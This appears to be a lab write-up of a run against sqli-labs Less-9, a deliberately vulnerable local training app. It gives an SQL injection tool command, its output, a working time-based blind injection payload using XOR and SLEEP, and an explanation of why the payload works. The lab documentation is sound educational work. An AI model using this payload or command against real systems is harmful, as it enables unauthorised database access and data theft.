# LAB-15 — sqli-labs Less-9 (time-based, no observable difference)

**Target** `http://127.0.0.1:8081/Less-9/?id=1`
**Transcript** [`../transcripts/LAB-15-sqlilabs-less9-time.txt`](../transcripts/LAB-15-sqlilabs-less9-time.txt)

Less-9 returns `You are in...........` for **every** input — valid, invalid, or
syntactically broken. There is no boolean oracle at all, which is what
distinguishes it from Less-8.

## The run

```sh
sqlex -u "http://127.0.0.1:8081/Less-9/?id=1" -t T -b --flush-session \
      --threads 4 --time-sec 2 --current-db
```

## Result

```
  Technique: time-based blind
  Payload  : 'XOR(SELECT(0)FROM(SELECT(SLEEP(2)))a)XOR'Z
  Evidence : baseline mean=0.00s stddev=0.00s max=0.00s threshold=1.50s;
             sleep(0) avg 0.00s, sleep(2) avg 2.00s, sleep(4) 4.00s
             — delay scales with the injected value

[INFO] current database: 'security'
```

Two things are worth noting in that payload. It found the **string** context
(leading `'`, trailing `'Z` to re-balance the quote the application appends), and
it used `XOR` rather than `AND` — `AND SLEEP(2)` short-circuits when the left
side is false, so the sleep would not fire on a non-matching row and detection
would be unreliable. `XOR` always evaluates both sides.

79 requests, 44.5s.
